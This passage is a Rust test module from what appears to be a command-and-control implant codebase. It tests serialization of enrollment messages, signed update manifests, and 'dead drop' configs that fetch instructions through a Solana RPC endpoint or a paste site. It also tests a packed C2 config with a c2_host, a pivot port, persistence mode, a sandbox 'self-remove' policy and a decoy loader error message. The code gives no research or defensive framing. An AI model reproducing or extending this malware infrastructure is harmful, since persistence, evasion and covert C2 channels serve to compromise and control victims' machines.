        let ch = EnrollChallenge { nonce: "ab12".into() };
        let json = serde_json::to_string(&ch).unwrap();
        assert_eq!(json, "[\"ab12\"]");
        let rt: EnrollChallenge = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.nonce, "ab12");

        let resp = EnrollResponse { pubkey: "cHVi".into(), signature: "c2ln".into() };
        let json = serde_json::to_string(&resp).unwrap();
        assert_eq!(json, "[\"cHVi\",\"c2ln\"]");
        let rt: EnrollResponse = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.pubkey, "cHVi");
        assert_eq!(rt.signature, "c2ln");
    }

    #[test]
    fn test_update_manifest_wire_and_canonical() {
        let m = UpdateManifest {
            version: "1.2.3".into(),
            sha256: "aa".into(),
            signature: "c2ln".into(),
            target_os: "linux".into(),
            target_arch: "x86_64".into(),
            dep_abi: "musl".into(),
        };
        let json = serde_json::to_string(&m).unwrap();
        assert_eq!(json, "[\"1.2.3\",\"aa\",\"c2ln\",\"linux\",\"x86_64\",\"musl\"]");
        let rt: UpdateManifest = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.version, "1.2.3");
        assert_eq!(rt.dep_abi, "musl");
        // The canonical signed form excludes the signature itself.
        assert_eq!(m.canonical_bytes(), b"RCM-UPDATE/1|1.2.3|aa|linux|x86_64|musl".to_vec());
    }

    #[test]
    fn test_dead_drop_config_wire_round_trip() {
        let d = DeadDropConfig {
            kind: "solana".into(),
            urls: vec!["https://rpc.example".into()],
            account: "So1Addr".into(),
            token: "tok".into(),
            refresh_secs: 600,
        };
        let json = serde_json::to_string(&d).unwrap();
        let rt: DeadDropConfig = serde_json::from_str(&json).unwrap();
        assert_eq!(rt.kind, "solana");
        assert_eq!(rt.refresh_secs, 600);
        // Truncated form: kind only, rest defaults.
        let min: DeadDropConfig = serde_json::from_str("[\"https\"]").unwrap();
        assert!(min.urls.is_empty());
        assert_eq!(min.refresh_secs, 1800);
    }

    #[test]
    fn test_c2config_unpack_accepts_v1_blob() {
        // A version-0x01 blob (built by a pre-A7 builder) must unpack with
        // the A7 fields at defaults. Build one by re-packing the current
        // config, then re-encoding it without the trailing fields.
        let config = full_config();
        let packed_v2 = config.pack();
        assert_eq!(packed_v2[0], 0x03);

        // Strip the trailing A7 fields by re-serializing the v1 prefix:
        // easiest faithful v1 blob = v2 blob with version byte flipped and
        // the four trailing fields removed. The trailing fields are, in
        // order: pack_str(country), pack_str(enroll_mode), dead_drop tag +
        // payload, u64 health timeout. Recompute their byte length instead
        // of parsing: pack them independently and cut the suffix.
        // The decoy tail (two Option<String> tags + payloads) sits behind
        // the A7 fields in v0x03 blobs; a v0x01/v0x02 blob ends before it.
        let mut decoy_tail = Vec::new();
        decoy_tail.push(1);
        pack_str(&mut decoy_tail, config.sandbox_policy.as_ref().unwrap());
        decoy_tail.push(1);
        pack_str(&mut decoy_tail, config.decoy_message.as_ref().unwrap());
        assert!(packed_v2.ends_with(&decoy_tail), "test assumption: decoy tail layout");
        let packed_v2 = packed_v2[..packed_v2.len() - decoy_tail.len()].to_vec();

        let mut tail = Vec::new();
        pack_str(&mut tail, &config.country);
        pack_str(&mut tail, &config.enroll_mode);
        // dead_drop = Some(...) in full_config
        tail.push(1);
        config.dead_drop.as_ref().unwrap().pack_into(&mut tail);
        tail.extend_from_slice(&config.update_health_timeout_secs.to_le_bytes());

        assert!(packed_v2.ends_with(&tail), "test assumption: tail layout");

        // v0x02 blob (A7 tail present, decoy tail absent): decoy fields
        // default to None.
        let mut v2 = packed_v2.clone();
        v2[0] = 0x02;
        let rt2 = C2Config::unpack(&v2).expect("v2 blob must unpack");
        assert_eq!(rt2.country, "DE");
        assert_eq!(rt2.update_health_timeout_secs, 45);
        assert!(rt2.sandbox_policy.is_none());
        assert!(rt2.decoy_message.is_none());

        let mut v1 = packed_v2[..packed_v2.len() - tail.len()].to_vec();
        v1[0] = 0x01;

        let rt = C2Config::unpack(&v1).expect("v1 blob must unpack");
        assert_eq!(rt.c2_host, config.c2_host);
        assert_eq!(rt.auto_pivot_port, Some(5002));
        // fields fall back to defaults.
        assert!(rt.country.is_empty());
        assert!(rt.enroll_mode.is_empty());
        assert!(rt.dead_drop.is_none());
        assert_eq!(rt.update_health_timeout_secs, 60);
        // v0x03 fields fall back to defaults.
        assert!(rt.sandbox_policy.is_none());
        assert!(rt.decoy_message.is_none());
    }

    #[test]
    fn test_c2config_round_trip_a7_fields() {
        let config = full_config();
        let rt = C2Config::unpack(&config.pack()).expect("round-trip unpack");
        assert_eq!(rt.country, "DE");
        assert_eq!(rt.enroll_mode, "persist");
        assert_eq!(rt.sandbox_policy.as_deref(), Some("self-remove"));
        assert_eq!(rt.decoy_message.as_deref(), Some("custom loader error"));
        let dd = rt.dead_drop.as_ref().unwrap();
        assert_eq!(dd.kind, "https");
        assert_eq!(dd.urls, vec!["https://paste.example/raw/abc".to_string()]);
        assert_eq!(dd.refresh_secs, 900);
        assert_eq!(rt.update_health_timeout_secs, 45);
    }
}
